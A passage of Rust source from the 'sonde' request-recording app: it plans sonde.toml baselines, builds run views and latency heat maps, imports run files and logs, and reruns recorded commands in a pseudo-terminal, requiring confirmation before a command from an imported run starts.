/// written: a run of no program of its own, sonde's own demo job, a run
/// that failed or sent nothing, recorded where this machine has no folder,
/// a folder whose `sonde.toml` is another program's, or a file the run
/// changes nothing of. With it, whether the run becomes its program's
/// baseline as it is written (one with none yet: as `check --init` sets it).
type TomlPlan = (PathBuf, Option<String>, String, bool);
fn toml_plan_of(path: &str) -> Result<Option<TomlPlan>, String> {
    if origin(path) == Origin::Elsewhere {
        return Ok(None);
    }
    let Some(header) = header_of(Path::new(path)) else {
        return Ok(None);
    };
    if sonde_analysis::program::key_of(&header).is_none()
        || sonde_core::tour::is_tour(header.command.as_deref())
        || sonde_analysis::fixloop::failed(Path::new(path)).is_some()
    {
        return Ok(None);
    }
    let Some(dir) = header
        .cwd
        .as_deref()
        .and_then(|d| sonde_analysis::code::local_dir(Path::new(d)))
    else {
        return Ok(None);
    };
    let s = open_run(path)?;
    if s.records.is_empty() {
        return Ok(None);
    }
    let pr = sonde_analysis::profile::profile(
        &s.records,
        &crate::state::request_prices_for(&s.header.endpoint),
    );
    let mut ob =
        sonde_analysis::episode::observations_of(&s.header, &s.records, &episodes(&s.records));
    let rp = sonde_analysis::program::run_point(
        path,
        &s.header.created.to_rfc3339(),
        &s.records,
        &pr,
        &ob,
    );
    // the file there is: the run's project's (another program's is not touched)
    let found = sonde_analysis::project::find(&dir);
    let project = match &found {
        Some(f) => match sonde_analysis::project::of_run(&header, None) {
            Some(p) if p.path.as_deref() == Some(f.as_path()) => Some(p),
            _ => return Ok(None),
        },
        None => None,
    };
    let check = project
        .as_ref()
        .map(|p| p.file.check.clone())
        .unwrap_or_default();
    sonde_analysis::program::mark_expected(&mut ob, &check.expect);
    let tolerance = check.tolerance.unwrap_or(10.0);
    // held as `check --init` holds it: to the program's baseline (this run,
    // where it has none yet), one text for both
    let base = sonde_analysis::program::key_of(&header)
        .and_then(|k| baselines().get(&k).cloned())
        .map(|name| sonde().paths().runs().join(name))
        .filter(|p| p.is_file());
    // (a run that cannot be a baseline, a file from elsewhere, is held to
    // the one the program is given later)
    let settable = baseline_name(&sonde().paths().runs(), path).is_ok();
    let held = match &base {
        None if settable => sonde_analysis::program::Held::Set,
        _ => sonde_analysis::program::Held::Baseline,
    };
    let base_point = base.as_deref().and_then(run_point);
    let init =
        sonde_analysis::program::init_file(&rp, base_point.as_ref(), &ob, &header, tolerance, held);
    let set = held == sonde_analysis::program::Held::Set;
    Ok(match found {
        None => Some((dir.join("sonde.toml"), None, init.text, set)),
        Some(f) => {
            let before = std::fs::read_to_string(&f).map_err(err_msg)?;
            let loose = check
                .known()
                .map(|k| sonde_analysis::program::loose(&ob, &k))
                .unwrap_or_default();
            sonde_analysis::program::init_change(&before, &init, &loose)
                .map(|after| (f, Some(before), after, set))
        }
    })
}

/// What [`Runs::view`] returns: the totals, the findings and the first
/// page of operations, built from the analysis kept.
fn view_of(path: &str) -> Result<JsonValue, String> {
    view_read(path, analysis_stamped(path)?)
}

/// [`view_of`] what was read.
fn view_read(
    path: &str,
    (s, a, version): (Arc<RunFile>, Arc<Analysis>, Version),
) -> Result<JsonValue, String> {
    let mut view = a.view(path, &s.header);
    // the version of the file it is of, given back with every page asked of
    // it: a finished run's (compressed) only, as one still written grows
    // between a view and its pages (34.8.0's review)
    if version.whole {
        view.insert("stamp".into(), json!(stamp_text(&version.at)));
    }
    // the SDK that sent most of its requests ("boto3 1.34"), for the header
    view.insert(
        "sdk".into(),
        json!(sonde_proxy::callers::sdk_of(&s.records)),
    );
    // where its file came from: its command is the user's own only when
    // sonde recorded it here
    if origin(path) == Origin::Elsewhere {
        view.insert("external".into(), json!(true));
    }
    // whether it has output to show (a line not blank once its colours go): its Output tab is there from the
    // first frame, not once its lines are read
    view.insert(
        "output".into(),
        json!(
            s.logs
                .iter()
                .any(|c| !sonde_analysis::logs::strip_ansi(&c.text).trim().is_empty())
        ),
    );
    if let Some(profile) = view.get_mut("profile") {
        heat_met(
            profile,
            &s.records,
            &crate::state::request_prices_for(&s.header.endpoint),
            None,
        );
    }
    Ok(with_trials(JsonValue::Object(view), path))
}

/// The heat map's cells (`profile.heat`: a prefix and a slice) with what their requests met: their p95 (`p95Ms`), how
/// many failed (`failed`: not a miss) and how many the store throttled (`throttled`: 503 SlowDown, 429) — what the
/// board's "which prefixes were slow or failed, and when?" draws. Of the same requests, slices (`origin`, as the
/// profile's) and prefixes as the cells; added to the profile handed to the app alone (an app that does not read them
/// reads the cells as before).
fn heat_met(
    profile: &mut JsonValue,
    records: &[reqlog::Record],
    prices: &sonde_analysis::profile::RequestPrices,
    origin: Option<i64>,
) {
    use std::collections::HashMap;
    let Some(heat) = profile.get_mut("heat").and_then(|h| h.as_array_mut()) else {
        return;
    };
    if heat.is_empty() {
        return;
    }
    let Some(tl) = sonde_analysis::profile::Timeline::from_origin(records, origin) else {
        return;
    };
    let (_, _, slots) = sonde_analysis::profile::prefix_stats(records, prices);
    // a cell's latencies, its failures and its throttles
    let mut met: HashMap<(usize, usize), (Vec<f64>, usize, usize)> = HashMap::new();
    for (r, slot) in records.iter().zip(&slots) {
        let c = met.entry((*slot as usize, tl.bin_of(r))).or_default();
        // as every figure takes a request's time: never negative, never past a day
        c.0.push(if r.latency_ms.is_finite() {
            r.latency_ms.clamp(0.0, reqlog::MAX_LATENCY_MS)
        } else {
            0.0
        });
        c.1 += usize::from(r.is_error() && !sonde_analysis::summary::is_miss(r));
        // the store asking to slow down, not sonde in its place (a trial's injected 503)
        c.2 += usize::from(
            r.rare().injected.is_none()
                && (matches!(r.status, Some(503 | 429))
                    || r.rare()
                        .error_body
                        .as_deref()
                        .is_some_and(|b| b.contains("<Code>SlowDown</Code>"))),
        );
    }
    for cell in heat.iter_mut() {
        let at = |k: &str| cell.get(k).and_then(JsonValue::as_u64).map(|v| v as usize);
        let (Some(prefix), Some(bin)) = (at("prefix"), at("bin")) else {
            continue;
        };
        let Some((took, failed, throttled)) = met.get_mut(&(prefix, bin)) else {
            continue;
        };
        took.sort_by(f64::total_cmp);
        let p95 = sonde_analysis::profile::percentile(took, 0.95);
        if let Some(c) = cell.as_object_mut() {
            c.insert("p95Ms".into(), json!(p95));
            c.insert("failed".into(), json!(*failed));
            c.insert("throttled".into(), json!(*throttled));
        }
    }
}

/// [`Runs::stretch`] over `records`: those that started from `from_ms`
/// up to `to_ms` after the first one's start.
fn stretch_of(
    records: &[reqlog::Record],
    prices: &sonde_analysis::profile::RequestPrices,
    from_ms: f64,
    to_ms: f64,
) -> JsonValue {
    let t0 = records
        .iter()
        .map(|r| r.time.timestamp_micros())
        .min()
        .unwrap_or(0);
    let (from_us, to_us) = ((from_ms * 1000.0) as i64, (to_ms * 1000.0) as i64);
    let held: Vec<reqlog::Record> = records
        .iter()
        .filter(|r| {
            let at = r.time.timestamp_micros() - t0;
            at >= from_us && at < to_us
        })
        .cloned()
        .collect();
    // the stretch on the run's axis: its times from the run's start, its slices its own
    let origin = Some(t0);
    let (summary, signals, profile) = std::thread::scope(|scope| {
        let summary = scope.spawn(|| sonde_analysis::summary::summarize(&held));
        let signals = scope.spawn(|| sonde_analysis::signals::signals_from(&held, prices, origin));
        let profile = sonde_analysis::profile::profile_from(&held, prices, origin);
        (
            summary
                .join()
                .unwrap_or_else(|p| std::panic::resume_unwind(p)),
            signals
                .join()
                .unwrap_or_else(|p| std::panic::resume_unwind(p)),
            profile,
        )
    });
    let mut profile = to_json(profile);
    heat_met(&mut profile, &held, prices, origin);
    json!({ "summary": to_json(summary), "profile": profile, "signals": to_json(signals) })
}

/// Whether a run's file of `len` bytes is whole: compressed, a finished
/// run (one still written is not followed until it ends).
fn whole(path: &Path, len: u64) -> bool {
    len > 0 && sonde_analysis::run::is_compressed(path)
}

/// A page's query as the interface sends it.
fn query_of(query: JsonValue) -> Result<sonde_analysis::view::Query, String> {
    if query.is_null() {
        return Ok(Default::default());
    }
    serde_json::from_value(query).map_err(err_msg)
}

/// path → (bytes counted up to the last complete line, records in them)
static COUNTS: std::sync::LazyLock<
    Mutex<std::collections::HashMap<PathBuf, (u64, usize, Option<String>)>>,
> = std::sync::LazyLock::new(|| Mutex::new(std::collections::HashMap::new()));

/// Forgets what was read of a run file (it was removed or replaced).
fn forget(path: &Path) {
    CACHE.lock().remove(path);
    LIVE_SHOWN.lock().remove(path);
    COUNTS.lock().remove(path);
    POINTS.lock().remove(path);
    sonde_analysis::summary::forget(path);
}

/// The titles given to runs, by file name, as the folder's index keeps them.
fn titles() -> std::collections::BTreeMap<String, String> {
    sonde_analysis::index::of(&sonde().paths().runs())
        .runs
        .iter()
        .filter_map(|(name, e)| Some((name.clone(), e.title.clone()?)))
        .collect()
}

/// A run of the runs directory, by path: what may be renamed or
/// removed (not a file elsewhere on the disk).
fn own_run(path: &str) -> Result<(PathBuf, String), String> {
    let dir = sonde().paths().runs();
    own_run_in(&dir, path).map(|name| (dir.join(&name), name))
}

/// [`own_run`] for the runs directory `dir`: the file's name.
fn own_run_in(dir: &Path, path: &str) -> Result<String, String> {
    let p = Path::new(path);
    let name = p
        .file_name()
        .map(|n| n.to_string_lossy().into_owned())
        .unwrap_or_default();
    let here = p.parent().and_then(|d| d.canonicalize().ok());
    // a trial's run opens like any other, but is not a run in its own right:
    // it has no title, no baseline, and is removed with the run it is a trial of
    if here.is_some() && here == dir.join("trials").canonicalize().ok() {
        return Err(err_msg(
            "a trial goes with the run it is a trial of: rename, remove or set that run as baseline",
        ));
    }
    let inside = here.is_some() && here == dir.canonicalize().ok();
    if !inside || !name.ends_with(".sonde") || !p.is_file() {
        return Err(format!("{path} is not one of sonde's runs"));
    }
    // as the list names it (a dropped file's path may be spelled otherwise:
    // forward slashes on Windows, a symlinked folder)
    Ok(name)
}

/// Where a run's file came from: what decides whether its command may be
/// started on its word alone.
#[derive(Debug, Clone, Copy, PartialEq)]
enum Origin {
    /// Recorded by this sonde into its runs folder.
    Recorded,
    /// Anyone's: a file elsewhere on the disk, or one opened from elsewhere
    /// (a drop, a link, the system's Open, the picker) and kept as a copy.
    Elsewhere,
}

/// [`Origin`] of the run at `path`, for the runs directory `dir`: decided
/// from where the file is and the folder's index, never from the file
/// ([`sonde_analysis::index::recorded_in`], which `sonde show` asks too).
fn origin_in(dir: &Path, path: &Path) -> Origin {
    if sonde_analysis::index::recorded_in(dir, path) {
        Origin::Recorded
    } else {
        Origin::Elsewhere
    }
}

/// [`origin_in`] the runs directory.
fn origin(path: &str) -> Origin {
    origin_in(&sonde().paths().runs(), Path::new(path))
}

/// The refusal to start the command of a run from elsewhere: `kind:
/// "confirm"`, with the command and the folder exactly as they would run,
/// for the app to ask the user about.
fn confirm_first(command: &str, cwd: Option<&str>) -> String {
    json!({
        "sonde": true,
        "kind": "confirm",
        "message": "this run came from elsewhere: its command runs only once you have read and confirmed it",
        "command": command,
        "cwd": cwd,
    })
    .to_string()
}

/// Whether the command of a run of `origin` may start: one recorded here
/// may; one from elsewhere only when the call carries what the user was
/// shown and confirmed (`confirmed`: `{ command, cwd }`), and that is, to
/// the character, the `command` and `cwd` that would run. Anything else
/// (nothing, another command, the same one as a list shows it with its
/// values hidden) is refused with [`confirm_first`].
fn may_start(
    origin: Origin,
    command: &str,
    cwd: Option<&str>,
    confirmed: &JsonValue,
) -> Result<(), String> {
    if origin == Origin::Recorded {
        return Ok(());
    }
    let same = confirmed.is_object()
        && confirmed.get("command").and_then(|c| c.as_str()) == Some(command)
        && confirmed.get("cwd").and_then(|c| c.as_str()) == cwd;
    if same {
        Ok(())
    } else {
        Err(confirm_first(command, cwd))
    }
}

/// What running the run at `path` again starts, read from its file here
/// (the interface names the run, never the command): its command, the
/// folder it ran in and its endpoint. Refused for a run of no command, and
/// for one from elsewhere ([`origin_in`] `dir`) until confirmed
/// ([`may_start`]).
fn again_in(
    dir: &Path,
    path: &str,
    confirmed: &JsonValue,
) -> Result<(String, Option<String>, String), String> {
    let h = header_of(Path::new(path)).ok_or_else(|| err_msg(format!("{path}: no run to read")))?;
    h.command
        .as_deref()
        .filter(|c| h.scenario.is_none() && sonde_analysis::program::program_key(Some(c)).is_some())
        .ok_or_else(|| err_msg("only a run of a command can be run again"))?;
    // as typed, when recorded here: its file may hide a value in it, and a
    // command from elsewhere that does is not run with `…` in its place
    let command = sonde_analysis::typed::to_run(dir, &h)
        .map_err(|why| err_msg(format!("not run again: {why}")))?
        .ok_or_else(|| err_msg("only a run of a command can be run again"))?;
    may_start(
        origin_in(dir, Path::new(path)),
        &command,
        h.cwd.as_deref(),
        confirmed,
    )?;
    Ok((command, h.cwd, h.endpoint))
}

/// Adds a run file's text to the runs directory `dir` as [`Runs::import`]
/// says. It is marked as an import in the folder's index before it is
/// there: a file that could not be marked is not kept, so no copy of
/// someone else's run is ever taken for one recorded here ([`origin_in`]).
fn import_in(dir: &Path, name: &str, text: &str) -> Result<String, String> {
    // the same file opened again is the run it made, not a copy
    let digest = format!("{:016x}", fnv1a(text.as_bytes()));
    keep_import(dir, name, &digest, |path, stem| {
        // production traffic: an access log, CloudTrail events, a HAR, a trace
        if sonde_analysis::import::detect(text).is_some() {
            sonde_analysis::import::import(text, stem)
                .and_then(|(_, run)| sonde_analysis::import::save(&run, path).map_err(err_msg))
        } else {
            reqlog::private::write(path, text)
                .map_err(err_msg)
                .and_then(|()| {
                    RunFile::open(path)
                        .map(|_| ())
                        .map_err(|e| not_a_run(name, &e))
                })
        }
    })
}

/// Why the file `name` (no traffic sonde reads) did not open as a run: one
/// not named a run is said to be none of what sonde reads, as `sonde
/// import` says it (39.0: the app said "is not a run file"); a run, why.
fn not_a_run(name: &str, e: &str) -> String {
    if name.to_ascii_lowercase().ends_with(".sonde") {
        format!("{name}: {e}")
    } else {
        format!("{name}: {}", sonde_analysis::import::NOT_A_SOURCE)
    }
}

/// Adds the file at `from` to the runs directory `dir` as [`import_in`]
/// adds its text, read as a stream however large: a log through the
/// import's spool (as `sonde import` reads one), a run copied as it is
/// read. Its digest, the imports index's key, is of its content as
/// [`import_in`] takes it, summed as it is read.
fn import_file_in(dir: &Path, from: &Path) -> Result<String, String> {
    use std::io::{Read, Write};
    let said = |e: &dyn std::fmt::Display| format!("{}: {e}", from.display());
    // what the file is, by its first characters, and its digest
    let mut head = Vec::new();
    let mut digest = fnv1a(b"");
    {
        let mut content = content_of(from).map_err(|e| said(&e))?;
        let mut buf = vec![0u8; 1 << 16];
        loop {
            let n = match content.read(&mut buf) {
                Ok(0) => break,
                Ok(n) => n,
                Err(e) if e.kind() == std::io::ErrorKind::Interrupted => continue,
                Err(e) => return Err(said(&e)),
            };
            digest = fnv1a_more(digest, &buf[..n]);
            if head.len() < HEAD {
                head.extend_from_slice(&buf[..n.min(HEAD - head.len())]);
            }
        }
    }
    let name = from
        .file_name()
        .map(|n| n.to_string_lossy().into_owned())
        .unwrap_or_default();
    let digest = format!("{digest:016x}");
    let log = sonde_analysis::import::detect(&String::from_utf8_lossy(&head)).is_some();
    keep_import(dir, &name, &digest, |path, stem| {
        if log {
            // production traffic: spilled beside the run to be, never held
            let mut spool = sonde_analysis::import::Spool::create(dir).map_err(err_msg)?;
            spool.add_file(from)?;
            spool.seal(stem)?.save(path).map(|_| ()).map_err(err_msg)
        } else {
            let mut content = content_of(from).map_err(|e| said(&e))?;
            let mut out = std::io::BufWriter::new(reqlog::private::create(path).map_err(err_msg)?);
            std::io::copy(&mut content, &mut out)
                .and_then(|_| out.flush())
                .map_err(|e| said(&e))?;
            drop(out);
            RunFile::open(path)
                .map(|_| ())
                .map_err(|e| not_a_run(name.as_str(), &e))
        }
    })
}

/// The most of a file's start [`import_file_in`] reads to say what it is:
/// enough for [`sonde_analysis::import::detect`].
const HEAD: usize = 1 << 16;

/// Keeps an import named `name` whose content has `digest` in the runs
/// directory `dir`: the run that content made before when there is one,
/// else a new file that `write` writes (given its path and the name's
/// stem), marked as an import in the folder's index before it is written
/// and removed with the mark when it cannot be.
fn keep_import(
    dir: &Path,
    name: &str,
    digest: &str,
    write: impl FnOnce(&Path, &str) -> Result<(), String>,
) -> Result<String, String> {
    std::fs::create_dir_all(dir).map_err(err_msg)?;
    let stem: String = Path::new(name)
        .file_stem()
        .map(|s| s.to_string_lossy().into_owned())
        .unwrap_or_default()
        .chars()
        .map(|c| {
            if c.is_alphanumeric() || "-_.".contains(c) {
                c
            } else {
                '-'
            }
        })
        .collect();
    let stem = if stem.is_empty() {
        "imported".to_string()
    } else {
        stem
    };
    let path = sonde_analysis::run::fresh_path(dir, &stem);
    let kept = path
        .file_name()
        .map(|n| n.to_string_lossy().into_owned())
        .unwrap_or_default();
    // the content's run, looked up and marked under the folder's lock: two
    // imports of one file at once keep one copy, and no mark is written
    // over (a copy whose mark was lost would read as recorded here)
    let before = sonde_analysis::index::update(dir, |now| {
        match now
            .folder
            .imports
            .get(digest)
            .map(|n| dir.join(n))
            .filter(|p| p.is_file() && *p != path)
        {
            Some(p) => (vec![], Some(p)),
            None => (
                vec![(
                    digest.to_string(),
                    sonde_analysis::index::Change::Import(Some(kept.clone())),
                )],
                None,
            ),
        }
    })
    .map_err(|e| {
        sonde_analysis::run::unreserve(&path);
        err_msg(format!("{name}: not opened: {e}"))
    })?;
    if let Some(p) = before {
        sonde_analysis::run::unreserve(&path);
        return Ok(p.to_string_lossy().into_owned());
    }
    // let go of this copy's mark only while it is this copy's (another
    // import of the content may have marked its own since)
    let mark = |to: Option<String>| {
        sonde_analysis::index::update(dir, |now| {
            let ours = now.folder.imports.get(digest) == Some(&kept);
            (
                if ours {
                    vec![(
                        digest.to_string(),
                        sonde_analysis::index::Change::Import(to),
                    )]
                } else {
                    vec![]
                },
                (),
            )
        })
    };
    if let Err(e) = write(&path, &stem) {
        let _ = std::fs::remove_file(&path);
        let _ = mark(None);
        return Err(e);
    }
    Ok(path.to_string_lossy().into_owned())
}

/// Keeps the exit code a run ended with in its folder's index (one ended
/// by a signal: 128 and its number, as `sonde run` keeps it; none when its
/// wait failed).
fn keep_exit(run: &str, code: Option<i32>) {
    if let Some(c) = code {
        sonde_analysis::index::set(Path::new(run), sonde_analysis::index::Change::Exit(c));
    }
}

/// A run's verdicts for the app: each with the path of its trial's run
/// (the file keeps a name, which only this run's folder resolves).
fn trials_of(run: &Path) -> Vec<sonde_analysis::trial::Trial> {
    let program = header_of(run).and_then(|h| sonde_analysis::program::key_of(&h));
    let mut trials = sonde_analysis::trial::load_with_history(run, program.as_deref());
    for t in &mut trials {
        t.run = sonde_analysis::trial::run_path(run, t)
            .filter(|p| p.is_file())
            .map(|p| p.to_string_lossy().into_owned());
    }
    trials
}

/// A run's trials as a list row marks them: the scenario, how the program
/// stood, and the trial's own run where it is still there.
fn trial_marks(run: &Path) -> Vec<JsonValue> {
    sonde_analysis::trial::load(run)
        .iter()
        .map(|t| {
            json!({
                "scenario": t.scenario,
                "standing": t.standing,
                "run": sonde_analysis::trial::run_path(run, t)
                    .filter(|p| p.is_file())
                    .map(|p| p.to_string_lossy().into_owned()),
            })
        })
        .collect()
}

/// A run's view (taken, not copied) with what is known of its trials,
/// read fresh (the verdicts are written after the run's file, and beside it): a trial
/// says `trial: { scenario, of, clean }`, a clean run with verdicts
/// `trials: [...]`.
fn with_trials(mut v: JsonValue, path: &str) -> JsonValue {
    let p = Path::new(path);
    let scenario = v["header"]["scenario"].as_str().map(String::from);
    let Some(o) = v.as_object_mut() else {
        return v;
    };
    match scenario {
        Some(scenario) => {
            let of = o["header"]["trialOf"]
                .as_str()
                .or_else(|| o["header"]["trial_of"].as_str())
                .map(String::from);
            // the clean run is beside the folder the trial is in
            let clean = of
                .as_deref()
                .filter(|n| !n.contains(['/', '\\']))
                .and_then(|n| Some(p.parent()?.parent()?.join(n)))
                .filter(|c| c.is_file())
                .map(|c| c.to_string_lossy().into_owned());
            o.insert(
                "trial".into(),
                json!({ "scenario": scenario, "of": of, "clean": clean }),
            );
        }
        None => {
            let trials = trials_of(p);
            if !trials.is_empty() {
                with_trial_findings(o, &trials);
                o.insert("trials".into(), to_json(trials));
            }
            if let Some(r) = sonde_analysis::review::load(p) {
                o.insert("review".into(), to_json(r));
            }
        }
    }
    v
}

/// The verdicts that did not survive as findings of the run, each a
/// diagnosis of its own after the run's (no saving: last), as `sonde show`
/// adds them ([`sonde_analysis::view::Analysis::add_trials`]): the view's
/// findings are the kept analysis's, the verdicts are read fresh.
fn with_trial_findings(
    v: &mut serde_json::Map<String, JsonValue>,
    trials: &[sonde_analysis::trial::Trial],
) {
    for o in sonde_analysis::trial::findings(trials) {
        let Some(JsonValue::Array(found)) = v.get_mut("observations") else {
            return;
        };
        let at = found.len();
        let mut f = to_json(&o);
        f["operationsTotal"] = json!(0);
        found.push(f);
        let dx = json!({ "id": o.identity, "findings": [at], "identities": [o.identity] });
        match v.get_mut("diagnoses") {
            Some(JsonValue::Array(d)) => d.push(dx),
            _ => {
                v.insert("diagnoses".into(), json!([dx]));
            }
        }
    }
}

/// The budget a project gives its program in the `[check]` of the
/// `sonde.toml` found from `dir` upwards, read as `sonde check` reads it
/// ([`sonde_analysis::project`]): what the app draws on a chart as a line —
/// `max-waiting` in ms, `max-errors` a count. None without a file (or one
/// that does not read), or without either.
pub(crate) fn project_budget(dir: &Path) -> Option<Budget> {
    let check = sonde_analysis::project::of(dir).ok()??.file.check;
    let b = Budget {
        requests: check.max_requests.map(|n| n as u64),
        errors: check.max_errors.map(|n| n as u64),
        waiting_ms: check.max_waiting_ms().ok()?,
        transfer: check.max_transfer_bytes().ok()?,
    };
    (b != Budget::default()).then_some(b)
}

/// What a project's `[check]` allows its program, as its charts draw it.
#[derive(Debug, Default, PartialEq)]
pub(crate) struct Budget {
    requests: Option<u64>,
    errors: Option<u64>,
    waiting_ms: Option<f64>,
    /// The bytes the store sent (`max-transfer`).
    transfer: Option<u64>,
}

/// A trial's progress as the app hears it: `{ scenario, state }`, with the
/// verdict when the scenario is done.
fn trial_event(scenario: &str, trial: Option<&sonde_analysis::trial::Trial>) -> JsonValue {
    match trial {
        None => json!({ "scenario": scenario, "state": "running" }),
        Some(t) => json!({ "scenario": scenario, "state": "done", "trial": t }),
    }
}

/// Each program's command, as the newest of its runs wrote it.
#[derive(Default)]
struct Newest(std::collections::BTreeMap<String, (String, Option<String>)>);

impl Newest {
    fn insert(&mut self, key: String, run: (String, Option<String>)) {
        match self.0.get(&key) {
            Some(kept) if kept.0 >= run.0 => {}
            _ => {
                self.0.insert(key, run);
            }
        }
    }
    fn get(&self, key: &str) -> Option<String> {
        self.0.get(key).and_then(|r| r.1.clone())
    }
}

/// A terminal's question where the cursor is (a Device Status Report),
/// which its reader is to answer.
const ASKS_CURSOR: &str = "\x1b[6n";

/// Finds the cursor's question in a terminal's output as it comes, a piece
/// at a time: a question split between two reads is found in the second,
/// from the start of it the first left over.
#[derive(Default)]
struct CursorAsks {
    /// The end of the last piece that could begin the question.
    carried: String,
}

impl CursorAsks {
    /// How many times the output asks, this piece and what was carried.
    fn asked(&mut self, text: &str) -> usize {
        let joined = std::mem::take(&mut self.carried) + text;
        let n = joined.matches(ASKS_CURSOR).count();
        // the longest end of it that begins the question (all of it was
        // counted, and is not carried)
        let keep = (1..ASKS_CURSOR.len())
            .rev()
            .find(|&k| {
                k <= joined.len()
                    && joined.is_char_boundary(joined.len() - k)
                    && ASKS_CURSOR.starts_with(&joined[joined.len() - k..])
            })
            .unwrap_or(0);
        self.carried = joined[joined.len() - keep..].to_string();
        n
    }
}

/// The command a run's shell is given: as the run keeps it, every
/// separator, pipe and quote where it was written, with `{trial}` alone
/// replaced (`clean`, or the scenario's name under one).
fn command_under(command: &str, trial: Option<&str>) -> String {
    command.replace("{trial}", trial.unwrap_or("clean"))
}

/// How long the app's quit waits for the requests in flight: the system
/// gives a quitting app 200 ms in all (Native Shell's `quit` event).
const QUIT_GRACE: std::time::Duration = std::time::Duration::from_millis(60);

/// The app is quitting: the program being recorded is ended (with what it
/// started), a running trial is stopped, and the recording is written as a
/// finished run. A trial keeps nothing, as when it is stopped by hand:
/// its half-recorded run and those of the scenarios before it go.
/// What it ended: `{ program, trial, run }`.
async fn end_for_quit() -> JsonValue {
    use std::sync::atomic::Ordering::SeqCst;
    let trial = TRYING.load(SeqCst);
    if trial {
        TRIAL_STOPPED.store(true, SeqCst);
    }
    // (a program still starting is ended as it runs)
    let program = stop_program(true) | data::stop();
    RUNNING.lock().take();
    let recording = RECORDING.lock().take();
    let mut run = None;
    if let Some(r) = recording {
        let path = r.path.clone();
        // (on the runtime's own threads, as every recording is finished)
        let _ = background(r.finish_within(QUIT_GRACE)).await;
        if trial {
            // (the run it is a trial of is beside the folder it is in)
            let _ = std::fs::remove_file(&path);
        } else {
            run = Some(path.to_string_lossy().into_owned());
        }
    }
    if trial {
        // (its runs of the data are in no one's place, but in that folder)
        let of = TRIAL_OF.lock().take();
        if let Some(clean) = of {
            sonde_analysis::trial::remove(&clean);
        }
    }
    json!({ "program": program, "trial": trial, "run": run })
}

/// A trial is running, and was asked to stop ([`Runs::kill`]).
static TRYING: std::sync::atomic::AtomicBool = std::sync::atomic::AtomicBool::new(false);
/// The run the trial under way is of (its run's file).
static TRIAL_OF: Mutex<Option<PathBuf>> = Mutex::new(None);
static TRIAL_STOPPED: std::sync::atomic::AtomicBool = std::sync::atomic::AtomicBool::new(false);

/// One run of `command` in a pseudo-terminal, recorded: the exit code and
/// the run's file. `{trial}` in the command (and `SONDE_TRIAL`) is
/// `clean`, or the scenario's name under one, so each run can have a place
/// of its own; the run keeps the command as it was written.
#[allow(clippy::too_many_arguments)]
async fn run_recorded(
    command: &str,
    cwd: Option<&str>,
    endpoint: String,
    policy: String,
    cols: f64,
    rows: f64,
    output: &Callback<JsonValue>,
    under: Option<Under>,
    // a terminal shows the output and answers what the program asks of it
    // (Run); none does for a trial's runs or a clean run made for one
    terminal: bool,
) -> Result<(Option<i32>, String), String> {
    let Some(launch) = Launch::begin() else {
        return Err(busy());
    };
    let trial = under.as_ref().map(|u| u.scenario.name.clone());
    let of_trial = trial.is_some();
    let dir = crate::run::folder(cwd);
    let callers = names_callers(dir.as_deref())?;
    let demo = demo_job(command, &endpoint);
    let view = begin(
        endpoint,
        policy,
        Some(command.to_string()),
        dir.clone(),
        under,
    )
    .await?;
    if demo {
        drop(launch);
        return play_demo_job(view, dir.as_deref(), output, trial.as_deref()).await;
    }
    // where the program is as it runs, as `sonde run` has it (a trial's runs
    // are read for their requests alone)
    let folder = (callers && trial.is_none())
        .then(|| sonde_analysis::vitals::Folder::make(&sonde().paths().data_dir))
        .flatten();
    let (env_set, env_unset, writer, path) = {
        let g = RECORDING.lock();
        // (stopped, or the app quitting, since it began)
        let Some(r) = g.as_ref() else {
            return Err(err_msg(STOPPED_AS_IT_BEGAN));
        };
        let (mut set, unset) = program_env(r, callers, trial.as_deref().unwrap_or("clean"));
        set.extend(folder.as_ref().map(|f| f.env()));
        (
            set,
            unset,
            r.writer.clone(),
            r.path.to_string_lossy().into_owned(),
        )
    };
    let began: Began = (chrono::Utc::now(), std::time::Instant::now());
    let started = crate::run::spawn(
        &command_under(command, trial.as_deref()),
        cwd,
        &env_set,
        &env_unset,
        cols as u16,
        rows as u16,
    );
    let (mut out_rx, exit_rx, handle) = match started {
        Ok(x) => x,
        Err(e) => {
            let r = RECORDING.lock().take();
            if let Some(r) = r {
                let _ = background(r.finish()).await;
            }
            return Err(err_msg(format!("cannot start {command}: {e}")));
        }
    };
    let watch = trial
        .is_none()
        .then(|| sonde_analysis::vitals::Watch::begin(handle.pid(), folder, writer.clone()));
    launch.hold(handle);
    match &trial {
        None => output.post(json!({ "started": view })),
        Some(t) => output.post(json!({ "started": view, "scenario": t })),
    };
    let mut decoder = crate::run::Utf8Stream::default();
    let mut keeper = sonde_analysis::logs::Keeper::new(writer.clone(), 1);
    let mut asks = CursorAsks::default();
    let mut exit_rx = exit_rx;
    let mut code = None;
    let mut exited = false;
    // after the program exits on Windows: what is left to read, briefly
    let mut drain: Option<tokio::time::Instant> = None;
    loop {
        let deadline = drain.unwrap_or_else(|| {
            tokio::time::Instant::now() + std::time::Duration::from_secs(86_400)
        });
        tokio::select! {
            bytes = out_rx.recv() => match bytes {
                Some(bytes) => {
                    let text = decoder.push(&bytes);
                    // Windows' pseudo-console asks where the cursor is as it
                    // starts and holds the program until it is told. A run's
                    // terminal answers; a run with none (a trial's, a clean
                    // run made to try again) is answered here, or the program
                    // never starts. (each answered; it may come in two reads)
                    let asked = asks.asked(&text);
                    if !terminal
                        && asked > 0
                        && let Some(r) = RUNNING.lock().as_mut()
                    {
                        for _ in 0..asked {
                            r.write(b"\x1b[1;1R");
                        }
                    }
                    if !text.is_empty() {
                        keeper.reads(0, &text);
                        match &trial {
                            None => output.post(json!({ "data": text })),
                            Some(t) => output.post(json!({ "data": text, "scenario": t })),
                        };
                    }
                }
                None => break,
            },
            c = &mut exit_rx, if !exited => {
                exited = true;
                code = c.unwrap_or(None);
                // ConPTY keeps the program's output open until the
                // pseudo-console closes, so a Windows run would never end:
                // close it, then read what is left. Elsewhere the output
                // closes when every process holding the terminal is gone.
                if cfg!(windows) {
                    RUNNING.lock().take();
                    drain = Some(tokio::time::Instant::now() + std::time::Duration::from_secs(2));
                }
            }
            _ = tokio::time::sleep_until(deadline), if drain.is_some() => break,
        }
    }
    if !exited {
        code = exit_rx.await.unwrap_or(None);
    }
    keeper.end();
    // how long the program ran: to its exit, not to its recording's end
    let ran = began.1.elapsed();
    RUNNING.lock().take();
    if let Some(w) = watch {
        w.end();
    }
    // its own recording only: the user may have stopped it and begun another
    let own = {
        let mut g = RECORDING.lock();
        g.take_if(|r| r.path == Path::new(&path))
    };
    // resolves once the file is whole: what reads it next reads all of it
    if let Some(r) = own
        && let Ok((_, Some(lost))) =
